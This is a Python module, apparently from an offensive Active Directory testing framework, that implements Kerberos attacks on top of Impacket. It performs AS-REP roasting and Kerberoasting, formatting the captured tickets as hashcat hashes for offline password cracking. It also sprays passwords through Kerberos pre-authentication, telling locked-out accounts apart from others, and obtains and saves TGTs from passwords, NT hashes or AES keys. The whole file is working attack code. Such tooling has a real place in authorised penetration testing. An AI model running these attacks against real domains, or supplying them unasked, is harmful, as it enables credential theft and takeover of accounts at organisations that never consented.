"""Kerberos AS-REQ/TGS-REQ primitives backing `kerberos.as-reproasting`,
`kerberos.kerberoasting`, `kerberos.password-spray`, and
`kerberos.get-tgt` — the same protocol exchanges Impacket's own
GetNPUsers.py/GetUserSPNs.py/getTGT.py scripts (and kerbrute's
passwordspray) perform, built on impacket.krb5 directly (ldap3/LdapClient
only ever finds *which* accounts to roast; it has no Kerberos AS-REQ/
TGS-REQ capability of its own).
"""
from __future__ import annotations

from binascii import hexlify, unhexlify
from dataclasses import dataclass
from typing import Optional

from froot.domains.ad.proto.auth import AuthContext

try:
    from pyasn1.codec.der import decoder
    from impacket.krb5 import constants
    from impacket.krb5.asn1 import AS_REP, TGS_REP
    from impacket.krb5.ccache import CCache
    from impacket.krb5.kerberosv5 import KerberosError, getKerberosTGS, getKerberosTGT
    from impacket.krb5.types import Principal
    from impacket.ntlm import compute_lmhash, compute_nthash
except ImportError:  # pragma: no cover - exercised only when impacket is absent
    getKerberosTGT = None


class KerberosRoastError(Exception):
    pass


def _require_impacket() -> None:
    if getKerberosTGT is None:
        raise KerberosRoastError(
            "the 'impacket' package is required for Kerberos roasting — pip install impacket"
        )


def _principal(name: str) -> "Principal":
    return Principal(name, type=constants.PrincipalNameType.NT_PRINCIPAL.value)


def asrep_roast_hash(target: str, auth: AuthContext, username: str) -> str:
    """AS-REP roast one account believed to have UF_DONT_REQUIRE_PREAUTH
    set. No credential for THIS account is needed — that's the attack —
    the operator's own `auth` only supplies --dc-ip/-d routing. Raises
    KerberosRoastError (e.g. "preauth required") if the account turns out
    not to be roastable after all."""
    _require_impacket()
    domain = auth.domain.upper()
    kdc_ip = auth.dc_ip or target
    try:
        tgt, _cipher, _key, _session_key = getKerberosTGT(
            _principal(username), "", domain, b"", b"", "", kdcHost=kdc_ip, kerberoast_no_preauth=True,
        )
    except KerberosError as exc:
        raise KerberosRoastError(f"{username}: {exc}") from exc

    as_rep = decoder.decode(tgt, asn1Spec=AS_REP())[0]
    enc_part = as_rep["enc-part"]
    etype = int(enc_part["etype"])
    cipher_bytes = enc_part["cipher"].asOctets()

    if etype in (17, 18):  # aes128/aes256 cts hmac sha1 96
        checksum, data = cipher_bytes[-12:], cipher_bytes[:-12]
        return f"$krb5asrep${etype}${username}${domain}${hexlify(checksum).decode()}${hexlify(data).decode()}"
    # rc4_hmac (23) and des_cbc_md5 (3) share this layout
    return (
        f"$krb5asrep${etype}${username}@{domain}:"
        f"{hexlify(cipher_bytes[:16]).decode()}${hexlify(cipher_bytes[16:]).decode()}"
    )


def _operator_tgt(target: str, auth: AuthContext):
    domain = auth.domain.upper()
    kdc_ip = auth.dc_ip or target
    client_principal = _principal(auth.username)

    if auth.nt_hash:
        return getKerberosTGT(
            client_principal, "", domain, unhexlify(auth.lm_hash), unhexlify(auth.nt_hash_only),
            auth.aes_key or "", kdcHost=kdc_ip,
        )

    password = auth.password or ""
    # Force RC4 first (matches GetUserSPNs.py) — most TGS session tickets
    # come back RC4-encrypted this way, maximizing odds of a crackable
    # hash; fall back to the cleartext password if the KDC rejects it.
    try:
        return getKerberosTGT(
            client_principal, "", domain, compute_lmhash(password), compute_nthash(password),
            auth.aes_key or "", kdcHost=kdc_ip,
        )
    except Exception:
        return getKerberosTGT(client_principal, password, domain, b"", b"", auth.aes_key or "", kdcHost=kdc_ip)


def kerberoast_hash(target: str, auth: AuthContext, target_username: str, target_spn: str) -> str:
    """Kerberoast one SPN-bearing account: get a TGT for the *authenticated
    operator* (`auth`), request a TGS for `target_spn` by the down-level
    logon name (DOMAIN\\sAMAccountName, the same trick GetUserSPNs.py uses
    — the KDC resolves it to the right ticket without us having to parse
    the SPN into service-class/instance parts ourselves), and format the
    ticket's encrypted part as a hashcat `$krb5tgs$` string."""
    _require_impacket()
    domain = auth.domain.upper()
    kdc_ip = auth.dc_ip or target

    try:
        tgt, cipher, _key, session_key = _operator_tgt(target, auth)
    except KerberosError as exc:
        raise KerberosRoastError(f"failed to get a TGT for {auth.principal}: {exc}") from exc

    principal_name = Principal()
    principal_name.type = constants.PrincipalNameType.NT_MS_PRINCIPAL.value
    principal_name.components = [f"{domain}\\{target_username}"]

    try:
        tgs, _cipher, _old_session_key, _session_key = getKerberosTGS(
            principal_name, domain, kdc_ip, tgt, cipher, session_key,
        )
    except KerberosError as exc:
        raise KerberosRoastError(f"failed to get a TGS for {target_spn}: {exc}") from exc

    decoded_tgs = decoder.decode(tgs, asn1Spec=TGS_REP())[0]
    enc_part = decoded_tgs["ticket"]["enc-part"]
    etype = int(enc_part["etype"])
    cipher_bytes = enc_part["cipher"].asOctets()
    realm = str(decoded_tgs["ticket"]["realm"])
    spn_field = target_spn.replace(":", "~")

    if etype in (17, 18):  # aes128/aes256 cts hmac sha1 96
        checksum, data = cipher_bytes[-12:], cipher_bytes[:-12]
        return (
            f"$krb5tgs${etype}${target_username}${realm}$*{spn_field}*$"
            f"{hexlify(checksum).decode()}${hexlify(data).decode()}"
        )
    if etype in (23, 3):  # rc4_hmac, des_cbc_md5
        return (
            f"$krb5tgs${etype}$*{target_username}${realm}${spn_field}*$"
            f"{hexlify(cipher_bytes[:16]).decode()}${hexlify(cipher_bytes[16:]).decode()}"
        )
    raise KerberosRoastError(f"{target_spn}: unsupported ticket etype {etype} for offline cracking")


def get_tgt(target: str, auth: AuthContext, *, service: Optional[str] = None):
    """Request a TGT for the authenticated operator and return
    (ticket, old_session_key) ready for save_ccache() — mirrors Impacket's
    own getTGT.py (password/hash/aesKey only; no PKINIT/certificate
    support, which would need a certificate-handling story this project
    doesn't have yet). `service` requests a Service Ticket directly
    through the AS-REQ instead (getTGT.py's own `-service` flag) — still
    saved the same way, a caller only ever wants to persist whatever came
    back as a ccache.

    Credential priority matches AuthContext's own documented resolution
    order (proto/auth.py's module docstring) minus the Kerberos-ticket
    case, since the whole point here is to not already have one: AES key
    > NT hash > password."""
    _require_impacket()
    domain = auth.domain.upper()
    kdc_ip = auth.dc_ip or target
    client_principal = _principal(auth.username)

    if auth.aes_key:
        lmhash, nthash, password, aes_key = b"", b"", "", auth.aes_key
    elif auth.nt_hash:
        lmhash, nthash, password, aes_key = unhexlify(auth.lm_hash), unhexlify(auth.nt_hash_only), "", ""
    else:
        lmhash, nthash, password, aes_key = b"", b"", auth.password or "", ""

    try:
        tgt, _cipher, old_session_key, _session_key = getKerberosTGT(
            client_principal, password, domain, lmhash, nthash, aes_key, kdcHost=kdc_ip, serverName=service,
        )
    except KerberosError as exc:
        raise KerberosRoastError(f"failed to get a TGT for {auth.principal}: {exc}") from exc
    return tgt, old_session_key


def save_ccache(ticket: bytes, old_session_key, path: str) -> None:
    """Write `ticket`/`old_session_key` (from get_tgt()) to `path` as a
    ccache file — the format `KRB5CCNAME`/-k/--kerberos everywhere in this
    project (auth.py, kerberos_client.py's own callers) expects."""
    ccache = CCache()
    ccache.fromTGT(ticket, old_session_key, old_session_key)
    ccache.saveFile(path)


@dataclass
class SprayResult:
    username: str
    valid: bool
    locked_out: bool = False
    note: str = ""


def check_password(target: str, domain: str, dc_ip: Optional[str], username: str, password: str) -> SprayResult:
    """Test one (username, password) pair via a real Kerberos AS-REQ — the
    same pre-auth probe kerbrute's `passwordspray` uses, so a wrong
    password never gets further than the KDC's own pre-auth check (no
    TGT, no session to clean up). Distinguishes "wrong password" from
    "no such user" and "account locked out/disabled" by KDC error code,
    and only raises KerberosRoastError for a genuine connection/protocol
    failure — every expected authentication outcome comes back as a
    SprayResult instead."""
    _require_impacket()
    kdc_ip = dc_ip or target
    try:
        getKerberosTGT(_principal(username), password, domain.upper(), b"", b"", "", kdcHost=kdc_ip)
    except KerberosError as exc:
        code = exc.getErrorCode()
        if code == constants.ErrorCodes.KDC_ERR_C_PRINCIPAL_UNKNOWN.value:
            return SprayResult(username, valid=False, note="no such user")
        if code == constants.ErrorCodes.KDC_ERR_CLIENT_REVOKED.value:
            return SprayResult(username, valid=False, locked_out=True, note="account locked out or disabled")
        if code == constants.ErrorCodes.KDC_ERR_PREAUTH_FAILED.value:
            return SprayResult(username, valid=False, note="wrong password")
        raise KerberosRoastError(f"{username}: {exc}") from exc
    except Exception as exc:
        raise KerberosRoastError(f"{username}: {exc}") from exc
    return SprayResult(username, valid=True)
